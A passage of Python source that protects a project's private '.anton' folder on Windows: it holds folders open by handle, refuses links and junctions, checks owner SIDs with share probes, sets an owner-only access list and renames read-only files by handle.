        owner = _windows_owner_sid(folder.path / name, follow=False)
    except pywintypes.error as exc:
        if exc.winerror in (winerror.ERROR_FILE_NOT_FOUND, winerror.ERROR_PATH_NOT_FOUND):
            return False
        raise PrivateFolderRefused(_could_not_check(relative), reason="unreadable") from exc
    return owner_sid_is_accepted(owner, user_sid=_windows_user_sid(relative=relative))


def _leave_tree_marker(protected: _Protected, *, relative: str) -> None:
    """Write the walk's marker in the private folder ``relative`` at the first of _TREE_MARKERS that is free.

    A name that already holds a marker, such as one a walk at the same time
    or anton wrote, counts as written. An entry at both names, or a write that
    fails, is logged and leaves no marker: the walk has checked every entry,
    so the folder is used, and the next use walks again.
    """
    body = PrivateTreeMarker(tightened_at=datetime.now(UTC)).model_dump_json(by_alias=True).encode() + b"\n"
    folder = protected.folder
    for name in _TREE_MARKERS:
        try:
            fd = dir_open(folder, name, os.O_WRONLY | os.O_CREAT | os.O_EXCL | O_NOFOLLOW, 0o600)
        except FileExistsError:
            if _is_tree_marker(protected, name, relative=f"{relative}/{name}"):
                return
            continue
        except OSError as exc:
            _warn_tree_marker_not_left(exc.strerror or str(exc))
            return
        try:
            with os.fdopen(fd, "wb") as stream:
                stream.write(body)
                stream.flush()
                os.fsync(stream.fileno())
        except OSError as exc:
            try:
                dir_unlink(folder, name)
            except OSError:
                pass
            _warn_tree_marker_not_left(exc.strerror or str(exc))
        return
    _warn_tree_marker_not_left("another entry holds each of its names")


def _warn_tree_marker_not_left(reason: str) -> None:
    """Warn that the walk finished but left no marker, so it runs again at the next use."""
    logger.warning(
        "Checked every entry in a project's .anton but left no marker; the check runs again at the next use",
        extra={"event": "private_tree_marker_not_left", "reason": reason},
    )


class _WindowsHold(NamedTuple):
    """A Windows folder _windows_directory holds open: its handle, and what its checks found."""

    # pywin32's handle on the folder, open while the block runs.
    handle: object
    checked: _WindowsChecked


@contextmanager
def _windows_directory(path: Path, *, link_refusal: str, private_as: str | None = None) -> Iterator[_WindowsHold]:
    """Hold the Windows folder at ``path`` open so no other open may rename or delete it, refusing a link there.

    The handle asks to list the folder (FILE_LIST_DIRECTORY), an access
    Windows checks against the sharing of every other open, and shares
    reads and writes but not delete (_open_windows_directory). So while it
    is open, an open that asks for DELETE on the folder, which a rename or a
    delete of it needs, fails with a sharing violation. An access such as
    FILE_READ_ATTRIBUTES or READ_CONTROL alone takes no part in those
    checks and would stop nothing. Where this account may not list the
    folder, or another open already holds it in a way that refuses that
    access, it is held without that access, as before, and nothing stops a
    rename while it is held (_open_held_windows_directory).

    With ``private_as``, the folder's name relative to the project, also check
    its owner and give it the owner-only list (_protect_windows_directory).
    A folder this account may not open to change its list is opened to read
    its owner instead (_open_a_folder_this_account_may_not_change). Either
    way, the link check, the owner check and its probe run while the one
    handle holds the folder, so they reach this folder and nothing swapped in
    for it. The hold doesn't stop a change in place: the owner of an empty
    folder can make it a link while the checks run. So the link check runs
    again once they are done (_held_folder_is_a_link). Both checks refuse
    only a link, a junction or another name surrogate: a cloud file's reparse
    point, which a sync client such as OneDrive may add to the folder at any
    time, passes both. Yields the handle, whether the folder's volume records
    owners (a FAT or exFAT drive, and a share that reports the server's own
    owners, don't, and the folder is then used as it is), and whether the
    folder took the owner-only list in this use.
    """
    import ntsecuritycon
    import pywintypes
    import win32con
    import win32file
    import winerror

    private = private_as is not None
    if private and not _volume_keeps_acls(path):
        _warn_modes_not_kept(path, "volume_keeps_no_acls")
        private = False
    access = ntsecuritycon.FILE_READ_ATTRIBUTES
    if private:
        access |= win32con.READ_CONTROL | win32con.WRITE_DAC
    may_change_list = private
    try:
        handle = _open_held_windows_directory(path, access=access)
    except pywintypes.error as exc:
        if not (private and exc.winerror == winerror.ERROR_ACCESS_DENIED):
            raise
        handle = _open_a_folder_this_account_may_not_change(path, relative=private_as)
        may_change_list = False
    try:
        attrs = win32file.GetFileInformationByHandle(handle)[0]
        if _held_folder_is_a_link(attrs, path):
            raise PrivateFolderRefused(link_refusal, reason="link")
        if not attrs & stat.FILE_ATTRIBUTE_DIRECTORY:
            raise NotADirectoryError("Expected a project directory")
        checked = _USED_AS_IT_IS
        if may_change_list:
            checked = _protect_windows_directory(handle, path=path, relative=private_as)
        elif private:
            checked = _check_a_folder_this_account_may_not_change(handle, path=path, relative=private_as)
        if private_as is not None and _held_folder_is_a_link(win32file.GetFileInformationByHandle(handle)[0], path):
            raise PrivateFolderRefused(link_refusal, reason="link")
        yield _WindowsHold(handle=handle, checked=checked)
    finally:
        handle.Close()


def _held_folder_is_a_link(attrs: int, path: Path) -> bool:
    """Whether the Windows folder held open at ``path``, whose attributes by handle are ``attrs``, is a link.

    It is when it carries a reparse point whose tag is a name surrogate, as a
    symbolic link's and a junction's are. A cloud file's tag, such as
    OneDrive's, is not one. The tag is read by ``path``, which names the held
    folder while the hold stops a rename (_windows_directory).
    """
    return bool(attrs & stat.FILE_ATTRIBUTE_REPARSE_POINT) and bool(os.lstat(path).st_reparse_tag & _NAME_SURROGATE)


def _open_held_windows_directory(path: Path, *, access: int):
    """Open the Windows folder at ``path`` with ``access`` and FILE_LIST_DIRECTORY, to hold it as _windows_directory says.

    Windows refuses FILE_LIST_DIRECTORY where this account may not list the
    folder (ERROR_ACCESS_DENIED), and where another open holds the folder
    without sharing reads, or holds DELETE on it, as a delete of the folder
    under way does (ERROR_SHARING_VIOLATION). The folder is then opened with
    ``access`` alone. That open works where it worked before, since Windows
    checks no sharing for it, but it stops no rename. A file made or opened
    in a folder the_users_folder holds is still checked by its handle before
    anything is written to it (_outside_the_held_folder).
    """
    import ntsecuritycon
    import pywintypes
    import winerror

    try:
        return _open_windows_directory(path, access=access | ntsecuritycon.FILE_LIST_DIRECTORY)
    except pywintypes.error as exc:
        if exc.winerror not in (winerror.ERROR_ACCESS_DENIED, winerror.ERROR_SHARING_VIOLATION):
            raise
    return _open_windows_directory(path, access=access)


def _open_windows_directory(path: Path, *, access: int):
    """Open the Windows folder at ``path`` with ``access``, never following a link there.

    The open shares reads and writes but not delete. That stops another
    open from renaming or deleting the folder only while ``access`` holds
    one Windows checks sharing against, such as FILE_LIST_DIRECTORY
    (_open_held_windows_directory).
    """
    import win32con
    import win32file

    return win32file.CreateFile(
        str(path),
        access,
        win32con.FILE_SHARE_READ | win32con.FILE_SHARE_WRITE,
        None,
        win32con.OPEN_EXISTING,
        win32con.FILE_FLAG_BACKUP_SEMANTICS | win32file.FILE_FLAG_OPEN_REPARSE_POINT,
        None,
    )


def _open_a_folder_this_account_may_not_change(path: Path, *, relative: str):
    """Open the Windows folder at ``path``, which this account may not open to change its list, to read its owner.

    The handle opens a link itself and holds the folder as
    _open_held_windows_directory says: where this account may list it, no
    other open may rename it while its owner is read and its probe made. A
    folder whose owner this account may not even read belongs to another
    account, since only its owner can have kept this account out, and is
    refused, named by ``relative``.
    """
    import ntsecuritycon
    import pywintypes
    import win32con
    import winerror

    try:
        return _open_held_windows_directory(path, access=ntsecuritycon.FILE_READ_ATTRIBUTES | win32con.READ_CONTROL)
    except pywintypes.error as exc:
        if exc.winerror != winerror.ERROR_ACCESS_DENIED:
            raise
        raise PrivateFolderRefused(_belongs_to_another_account(relative), reason="another_account") from exc


def _check_a_folder_this_account_may_not_change(handle, *, path: Path, relative: str) -> _WindowsChecked:
    """Refuse the open Windows folder at ``path``, whose list this account may not change, unless its volume records no owner.

    A folder whose owner is another account belongs to another account. Only
    a folder the user, Administrators or SYSTEM owns gets the message that its
    list could not be applied. Returns, after one warning, only for a folder
    on a share that records no owner (_windows_owner_is_kept), which is used
    as it is. The caller's ``handle`` holds the folder while its owner is
    read and its probe made.
    """
    owner = _handle_owner_sid(handle)
    user_sid = _windows_user_sid(relative=relative)
    if _windows_owner_is_kept(path, held=handle, owner=owner, user_sid=user_sid, relative=relative):
        raise PrivateFolderRefused(_list_not_applied(relative), reason="list_not_applied")
    return _USED_AS_IT_IS


def _windows_owner_is_kept(folder: Path, *, held, owner: str, user_sid: str, relative: str) -> bool:
    """Check the Windows folder's owner SID ``owner``: True when it is one a private folder may have.

    The user, Administrators and SYSTEM are (owner_sid_is_accepted). Any other
    owner is refused, named by ``relative``, unless the folder is on a share
    (_held_on_a_share, by ``held``, the caller's handle on the folder) and a
    file this process makes in it reports an owner outside that set too
    (_windows_probe_owner). Then the share doesn't record who made a file, as
    one that reports the server's own owners, such as Samba's
    S-1-22-1-<uid>, does: the folder is used as it is, with one warning, and
    False is returned so its entries' owners go unchecked. A probe that can't
    be made or read, or that landed on another volume, leaves the refusal.

    On a local volume a foreign owner is refused without a probe. The probe
    takes the list of the folder that owner controls, which can grant that
    owner the right to take the probe as its own (WRITE_OWNER), and the
    probe's sharing mode doesn't stop that. So the owner could make the probe
    report a foreign owner before this process reads it. A FAT or exFAT
    drive, which keeps no lists and so records no owner, never gets here
    (_volume_keeps_acls). anton and cowork probe by the same rule.
    """
    if owner_sid_is_accepted(owner, user_sid=user_sid):
        return True
    if not _share_records_no_owner(folder, held=held, user_sid=user_sid):
        raise PrivateFolderRefused(_belongs_to_another_account(relative), reason="another_account")
    _warn_modes_not_kept(folder, "owner_not_kept")
    return False


def _share_records_no_owner(folder: Path, *, held, user_sid: str, strict: bool = False) -> bool:
    """Whether the Windows ``folder``, held open as ``held``, is on a share that records no owner.

    It is when the folder is on a share (_held_on_a_share) and a file this
    process makes in it reports an owner outside the accepted set too
    (_windows_probe_owner). False when the probe can't be made or read.
    """
    if not _held_on_a_share(held, strict=strict):
        return False
    probe_owner = _windows_probe_owner(folder, held=held)
    if strict and probe_owner is None:
        raise OSError(errno.EIO, "could not verify ownership on the database share")
    return probe_owner is not None and not owner_sid_is_accepted(probe_owner, user_sid=user_sid)


#: GetFinalPathNameByHandle's flags for the name a handle was opened by,
#: under the NT name of the device that holds it, such as
#: \Device\HarddiskVolume3 for a local volume. anton uses the same flags.
_FILE_NAME_OPENED = 0x8
_VOLUME_NAME_NT = 0x2
#: The NT device every network redirector, SMB's included, answers under.
_NETWORK_DEVICE = "\\device\\mup\\"


def _held_on_a_share(held, *, strict: bool = False) -> bool:
    """Whether the Windows folder open as ``held`` is on a network share.

    It is when Windows names the folder under the network device
    (\\Device\\Mup), by the handle, so a folder its owner has made a link to a
    share since it was opened still answers for the local folder held. False
    when Windows can't say, so a foreign owner is then refused.
    """
    import pywintypes
    import win32file

    try:
        name = win32file.GetFinalPathNameByHandle(held, _FILE_NAME_OPENED | _VOLUME_NAME_NT)
    except pywintypes.error as exc:
        if strict:
            raise OSError(str(exc)) from exc
        return False
    return name.lower().startswith(_NETWORK_DEVICE)


def _windows_probe_owner(folder: Path, *, held) -> str | None:
    """The owner SID of a new file this process makes in the Windows ``folder``, then deletes.

    CREATE_NEW never opens an entry already at the name, and the open never
    follows a reparse point at that name. The probe is made by path, though,
    and ``held``, the caller's handle on ``folder``, stops a rename but not a
    change in place: the owner of an empty folder can make it a link to a
    share in the meantime, and the path then leads there. So the probe counts
    only on the held folder's own volume, by its volume serial. None when the
    file can't be made, its owner or volume can't be read, or it is on
    another volume.
    """
    import ntsecuritycon
    import pywintypes
    import win32con
    import win32file

    volume = win32file.GetFileInformationByHandle(held)[4]
    probe = folder / f".cowork-owner-probe-{secrets.token_hex(8)}"
    try:
        handle = win32file.CreateFile(
            str(probe),
            ntsecuritycon.FILE_READ_ATTRIBUTES | win32con.READ_CONTROL,
            0,
            None,
            win32con.CREATE_NEW,
            win32con.FILE_ATTRIBUTE_NORMAL | win32file.FILE_FLAG_OPEN_REPARSE_POINT,
            None,
        )
    except pywintypes.error:
        return None
    try:
        if win32file.GetFileInformationByHandle(handle)[4] != volume:
            return None
        return _handle_owner_sid(handle)
    except pywintypes.error:
        return None
    finally:
        handle.Close()
        try:
            os.unlink(probe)
        except OSError:
            pass


def _volume_keeps_acls(path: Path, *, strict: bool = False) -> bool:
    """Whether the volume holding ``path`` stores access lists; True when Windows can't say."""
    import pywintypes
    import win32api
    import win32file

    try:
        root = win32file.GetVolumePathName(str(path))
        flags = win32api.GetVolumeInformation(root)[3]
    except pywintypes.error as exc:
        if strict:
            raise OSError(str(exc)) from exc
        return True
    return bool(flags & _FILE_PERSISTENT_ACLS)


def _windows_user_sid(*, relative: str) -> str:
    """The SID of the account this process runs as, read from its token.

    Raises PrivateFolderRefused naming ``relative`` when Windows won't say:
    a list without the user would lock the user out.
    """
    import pywintypes
    import win32api
    import win32con
    import win32security as security

    try:
        token = security.OpenProcessToken(win32api.GetCurrentProcess(), win32con.TOKEN_QUERY)
        try:
            user = security.GetTokenInformation(token, security.TokenUser)[0]
        finally:
            token.Close()
        return security.ConvertSidToStringSid(user)
    except pywintypes.error as exc:
        raise PrivateFolderRefused(_list_not_applied(relative), reason="list_not_applied") from exc


def _windows_owner_sid(path: str | Path, *, follow: bool) -> str:
    """The owner SID of the file or folder at ``path``, read by handle.

    Without ``follow`` the handle opens a link or junction itself, never what
    it points to.
    """
    import win32con
    import win32file

    flags = win32con.FILE_FLAG_BACKUP_SEMANTICS
    if not follow:
        flags |= win32file.FILE_FLAG_OPEN_REPARSE_POINT
    handle = win32file.CreateFile(
        str(path),
        win32con.READ_CONTROL,
        win32con.FILE_SHARE_READ | win32con.FILE_SHARE_WRITE | win32con.FILE_SHARE_DELETE,
        None,
        win32con.OPEN_EXISTING,
        flags,
        None,
    )
    try:
        return _handle_owner_sid(handle)
    finally:
        handle.Close()


def _handle_owner_sid(handle) -> str:
    """The owner SID of the Windows file or folder open as ``handle``."""
    import win32security as security

    descriptor = security.GetSecurityInfo(handle, security.SE_FILE_OBJECT, security.OWNER_SECURITY_INFORMATION)
    return security.ConvertSidToStringSid(descriptor.GetSecurityDescriptorOwner())


def _windows_owned_by_user(path: Path, *, follow: bool, relative: str) -> bool:
    """Whether the entry at ``path``, or with ``follow`` what it links to, has an accepted owner.

    False for a link to nothing, or for an entry this account may not read
    the owner of, since another account controls it. ``relative`` names the
    entry relative to the project if the user's SID can't be read.
    """
    import pywintypes
    import winerror

    try:
        owner = _windows_owner_sid(path, follow=follow)
    except pywintypes.error as exc:
        if exc.winerror in (
            winerror.ERROR_FILE_NOT_FOUND,
            winerror.ERROR_PATH_NOT_FOUND,
            winerror.ERROR_ACCESS_DENIED,
            winerror.ERROR_CANT_RESOLVE_FILENAME,
        ):
            return False
        raise
    return owner_sid_is_accepted(owner, user_sid=_windows_user_sid(relative=relative))


def _windows_file_is_the_users(path: Path, *, link: bool, strict: bool = False, probe: bool = True) -> bool:
    """The Windows half of _entry_is_the_users for the file at ``path``, a link when ``link``.

    The file's owner, and a link's target's too, must be the user,
    Administrators or SYSTEM (owner_sid_is_accepted), each read by handle. A
    volume with no access lists records no owner, and neither does a share
    whose probe reports a foreign owner too (_share_records_no_owner), so
    every file there counts as the user's. Without ``probe`` no probe file is
    made in the file's folder, and a foreign owner on a share answers False.
    False when an owner can't be read.
    """
    import ntsecuritycon
    import pywintypes

    if not _volume_keeps_acls(path, strict=strict):
        return True
    user_sid = _windows_user_sid(relative=path.name)
    try:
        owners = [_windows_owner_sid(path, follow=False)]
        if link:
            owners.append(_windows_owner_sid(path, follow=True))
    except pywintypes.error as exc:
        if strict:
            raise OSError(str(exc)) from exc
        return False
    if all(owner_sid_is_accepted(owner, user_sid=user_sid) for owner in owners):
        return True
    if not probe:
        return False
    try:
        held = _open_held_windows_directory(path.parent, access=ntsecuritycon.FILE_READ_ATTRIBUTES)
    except pywintypes.error as exc:
        if strict:
            raise OSError(str(exc)) from exc
        return False
    try:
        return _share_records_no_owner(path.parent, held=held, user_sid=user_sid, strict=strict)
    finally:
        held.Close()


def _protect_windows_directory(handle, *, path: Path, relative: str) -> _WindowsChecked:
    """Check the open folder's owner and give it the owner-only list.

    The owner must be the user, Administrators or SYSTEM
    (owner_sid_is_accepted). A list that is already owner-only
    (sddl_is_owner_only) is left as it is. Otherwise the list is replaced
    whole, in one call, with one protected from the parent's that grants
    SYSTEM, Administrators and the user full control. Plain deny entries
    stay; an entry with a condition goes, whether it allows or denies, and so
    do an object deny entry and a deny entry with no rights
    (_owner_only_entries): dropping a deny entry
    only gives SYSTEM, Administrators or the user more, never another
    account. Every other grant goes, OWNER RIGHTS and a grant to another
    account included, whoever added it, as the ticket's Windows check
    expects. The list is read back after the apply. A grant placed on a file
    or folder below stays: this replaces only the folder's own list.

    Returns that the owners are not kept, with the list left as it is, for a
    folder ``path`` on a share that records no owner (_windows_owner_is_kept).
    Otherwise the folder has the owner-only list, and the result says whether
    it took the list only now.
    """
    import win32security as security

    user_sid = _windows_user_sid(relative=relative)
    descriptor = security.GetSecurityInfo(
        handle,
        security.SE_FILE_OBJECT,
        security.OWNER_SECURITY_INFORMATION | security.DACL_SECURITY_INFORMATION,
    )
    owner = security.ConvertSidToStringSid(descriptor.GetSecurityDescriptorOwner())
    if not _windows_owner_is_kept(path, held=handle, owner=owner, user_sid=user_sid, relative=relative):
        return _USED_AS_IT_IS
    if sddl_is_owner_only(_dacl_sddl(descriptor), user_sid=user_sid):
        return _WindowsChecked(owners_kept=True, closed_this_run=False)

    root = path if relative == ".anton" else path.parent if relative == ".anton/memory" else None
    if root is not None:
        _invalidate_walk(PinnedDir(None, root), modes_kept=False)
    dacl = descriptor.GetSecurityDescriptorDacl()
    current = [] if dacl is None else _entries_pywin32_reads(dacl)
    owner_only = security.ACL()
    for entry in _owner_only_entries(current, user_sid=user_sid):
        sid = security.ConvertStringSidToSid(entry.sid)
        if entry.kind == _ACCESS_DENIED_ACE_TYPE:
            owner_only.AddAccessDeniedAceEx(security.ACL_REVISION_DS, entry.flags, entry.mask, sid)
        else:
            owner_only.AddAccessAllowedAceEx(security.ACL_REVISION_DS, entry.flags, entry.mask, sid)
    security.SetSecurityInfo(
        handle,
        security.SE_FILE_OBJECT,
        security.DACL_SECURITY_INFORMATION | security.PROTECTED_DACL_SECURITY_INFORMATION,
        None,
        None,
        owner_only,
        None,
    )
    actual = security.GetSecurityInfo(handle, security.SE_FILE_OBJECT, security.DACL_SECURITY_INFORMATION)
    if not sddl_is_owner_only(_dacl_sddl(actual), user_sid=user_sid):
        raise PrivateFolderRefused(_list_not_applied(relative), reason="list_not_applied")
    if root is not None:
        _invalidate_walk(PinnedDir(None, root), modes_kept=False)
    return _WindowsChecked(owners_kept=True, closed_this_run=True)


def _entries_pywin32_reads(dacl) -> list[_AccessEntry]:
    """The entries of the access list ``dacl`` (a ``PyACL``) that pywin32 reads, in order.

    ``PyACL.GetAce`` reads allow, deny, audit and object entries, and raises
    NotImplementedError for any other kind, such as a callback entry with a
    condition. Such an entry is passed over. In the owner-only list that
    replaces ``dacl``, plain deny entries stay; an entry with a condition
    goes, whether it allows or denies, and so does an object deny entry
    (_owner_only_entries). So a callback entry this can't read goes with
    every grant to another account.
    """
    entries: list[_AccessEntry] = []
    for index in range(dacl.GetAceCount()):
        try:
            ace = dacl.GetAce(index)
        except NotImplementedError:
            continue
        entries.append(_access_entry(ace))
    return entries


def _access_entry(ace) -> _AccessEntry:
    """pywin32's tuple for one entry of an access list (``PyACL.GetAce``) as an _AccessEntry.

    The tuple starts with the kind and flags and the rights, and ends with
    the SID, whatever the kind: an object entry carries its object types
    between them.
    """
    import win32security as security

    (kind, flags), mask = ace[0], ace[1]
    return _AccessEntry(kind=kind, flags=flags, mask=mask, sid=security.ConvertSidToStringSid(ace[-1]))


def _dacl_sddl(descriptor) -> str:
    """A security descriptor's access list as SDDL, such as ``D:PAI(A;OICI;FA;;;SY)``."""
    import win32security as security

    return security.ConvertSecurityDescriptorToStringSecurityDescriptor(
        descriptor, security.SDDL_REVISION_1, security.DACL_SECURITY_INFORMATION
    )


#: SetFileInformationByHandle's classes for FILE_BASIC_INFO, and for
#: FILE_RENAME_INFO with flags (Windows 10 1607 and later).
_FILE_BASIC_INFO = 0
_FILE_RENAME_INFO_EX = 22
#: FILE_RENAME_INFO's flags: replace a file at the new name; replace it even
#: while it is open, as POSIX does (Windows 10 1607 and later); and replace it
#: even when it is read-only (Windows 10 1809 and later).
_FILE_RENAME_FLAG_REPLACE_IF_EXISTS = 0x1
_FILE_RENAME_FLAG_POSIX_SEMANTICS = 0x2
_FILE_RENAME_FLAG_IGNORE_READONLY_ATTRIBUTE = 0x40
#: The errors an older Windows, or a volume such as a share, gives for a
#: rename class or flag it doesn't take: ERROR_INVALID_FUNCTION,
#: ERROR_NOT_SUPPORTED and ERROR_INVALID_PARAMETER. anton's
#: ``_RENAME_EX_UNSUPPORTED`` is the same set.
_RENAME_EX_UNSUPPORTED = frozenset({1, 50, 87})
#: FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE: a rename may
#: replace a file this process holds open only when it shares delete.
_SHARE_ALL = 0x7
#: The attributes FILE_BASIC_INFO may set on a file, as SetFileAttributes may.
_SETTABLE_ATTRIBUTES = (
    stat.FILE_ATTRIBUTE_READONLY
    | stat.FILE_ATTRIBUTE_HIDDEN
    | stat.FILE_ATTRIBUTE_SYSTEM
    | stat.FILE_ATTRIBUTE_ARCHIVE
    | stat.FILE_ATTRIBUTE_TEMPORARY
    | stat.FILE_ATTRIBUTE_OFFLINE
    | stat.FILE_ATTRIBUTE_NOT_CONTENT_INDEXED
)


def _replace_read_only_on_windows(folder: PinnedDir, source: str, target: str) -> None:
    """dir_replace for a read-only Windows file ``target`` in ``folder``: rename ``source`` over it.

    MoveFileEx, and so os.replace, won't replace a read-only file, so the
    rename goes by handle (_replace_by_handle). Raises OSError when Windows
    refuses, as dir_replace does.
    """
    import pywintypes

    target_path = _extended_path(folder.path / target)
    try:
        _replace_by_handle(_extended_path(folder.path / source), target_path)
    except pywintypes.error as exc:
        raise OSError(0, exc.strerror, target_path, exc.winerror) from exc


def _replace_by_handle(source: str, target: str) -> None:
    """Rename the Windows file at ``source`` over the read-only file at ``target``, keeping that file read-only.

    The rename is made by a handle on ``source``, and asks Windows to replace
    the file even though it is read-only
    (FILE_RENAME_FLAG_IGNORE_READONLY_ATTRIBUTE). The replaced file is left as
    it was, so its other name stays read-only. A build before Windows 10 1809
    refuses that flag, or may ignore it and answer ERROR_ACCESS_DENIED for
    the read-only file. The replaced file is then held open while it is
    replaced (_replace_holding_the_old_file), whose own refusal raises, so a
    real denial still refuses. If the system supports neither operation,
    leave the original and its other name read-only and refuse the split.
    """
    import win32con
    import win32file
    import winerror

    moved = win32file.CreateFile(
        source, win32con.DELETE, _SHARE_ALL, None, win32con.OPEN_EXISTING, win32file.FILE_FLAG_OPEN_REPARSE_POINT, None
    )
    try:
        try:
            _rename_by_handle(
                moved,
                target,
                flags=_FILE_RENAME_FLAG_REPLACE_IF_EXISTS | _FILE_RENAME_FLAG_IGNORE_READONLY_ATTRIBUTE,
            )
            return
        except OSError as exc:
            if exc.winerror not in _RENAME_EX_UNSUPPORTED and exc.winerror != winerror.ERROR_ACCESS_DENIED:
                raise
        if _replace_holding_the_old_file(moved, target):
            return
    finally:
        moved.Close()
    raise OSError(errno.ENOTSUP, "Windows cannot preserve the other name's read-only attribute")


def _replace_holding_the_old_file(moved, target: str) -> bool:
    """Replace the read-only file at ``target`` with the file open as ``moved``, holding the old file open.

    The old file's read-only attribute is cleared through its handle, the
    rename replaces the file while that handle is open
    (FILE_RENAME_FLAG_POSIX_SEMANTICS), and the attribute is set again
    through the handle, which still reaches the file's other name. False,
    with nothing changed, where Windows doesn't take that rename.
    """
    import ntsecuritycon
    import win32con
    import win32file

    replaced = win32file.CreateFile(
        target,
        ntsecuritycon.FILE_READ_ATTRIBUTES | ntsecuritycon.FILE_WRITE_ATTRIBUTES,
        _SHARE_ALL,
        None,
        win32con.OPEN_EXISTING,
        win32file.FILE_FLAG_OPEN_REPARSE_POINT,
        None,
    )
    try:
        attributes = win32file.GetFileInformationByHandle(replaced)[0] & _SETTABLE_ATTRIBUTES
        _set_attributes_by_handle(replaced, attributes & ~stat.FILE_ATTRIBUTE_READONLY)
        try:
            _rename_by_handle(
                moved,
                target,
                flags=_FILE_RENAME_FLAG_REPLACE_IF_EXISTS | _FILE_RENAME_FLAG_POSIX_SEMANTICS,
            )
        except OSError as exc:
            if exc.winerror not in _RENAME_EX_UNSUPPORTED:
                raise
            return False
        finally:
            _set_attributes_by_handle(replaced, attributes)
        return True
    finally:
        replaced.Close()


def _rename_by_handle(handle, target: str, *, flags: int) -> None:
    """Rename the Windows file open as ``handle`` to the absolute path ``target``, with FILE_RENAME_INFO's ``flags``."""
    import ctypes
    from ctypes import wintypes

    # The name's length in UTF-16 code units, as Windows counts it.
    units = len(target.encode("utf-16-le", "surrogatepass")) // 2

    class FileRenameInfo(ctypes.Structure):
        """Windows' FILE_RENAME_INFO, sized for ``target``: the rename's flags, no root folder, and the new name's length in bytes and its text."""

        _fields_ = (
            ("Flags", wintypes.DWORD),
            ("RootDirectory", wintypes.HANDLE),
            ("FileNameLength", wintypes.DWORD),
            ("FileName", ctypes.c_wchar * (units + 1)),
        )

    information = FileRenameInfo(Flags=flags, RootDirectory=None, FileNameLength=units * 2, FileName=target)
    _set_file_information(handle, _FILE_RENAME_INFO_EX, information)


def _set_attributes_by_handle(handle, attributes: int) -> None:
    """Set the attributes of the Windows file open as ``handle``, leaving its times as they are."""
    import ctypes
    from ctypes import wintypes

    class FileBasicInfo(ctypes.Structure):
        """Windows' FILE_BASIC_INFO: the file's four times, each left as it is at 0, and its attributes."""

        _fields_ = (
            ("CreationTime", ctypes.c_int64),
            ("LastAccessTime", ctypes.c_int64),
            ("LastWriteTime", ctypes.c_int64),
            ("ChangeTime", ctypes.c_int64),
            ("FileAttributes", wintypes.DWORD),
        )

    # A time of 0 leaves it as it is. So would attributes of 0, which
    # FILE_ATTRIBUTE_NORMAL stands for.
    information = FileBasicInfo(FileAttributes=attributes or stat.FILE_ATTRIBUTE_NORMAL)
    _set_file_information(handle, _FILE_BASIC_INFO, information)


def _set_file_information(handle, information_class: int, information) -> None:
    """SetFileInformationByHandle on the pywin32 ``handle``; raises OSError when Windows refuses."""
    import ctypes

    if not _set_file_information_by_handle()(
        int(handle), information_class, ctypes.addressof(information), ctypes.sizeof(information)
    ):
        raise ctypes.WinError(ctypes.get_last_error())


@functools.cache
def _set_file_information_by_handle():
    """kernel32's SetFileInformationByHandle, which pywin32 offers without FILE_RENAME_INFO's flags."""
    import ctypes
    from ctypes import wintypes

    function = ctypes.WinDLL("kernel32", use_last_error=True).SetFileInformationByHandle
    function.argtypes = (wintypes.HANDLE, ctypes.c_int, ctypes.c_void_p, wintypes.DWORD)
    function.restype = wintypes.BOOL
    return function
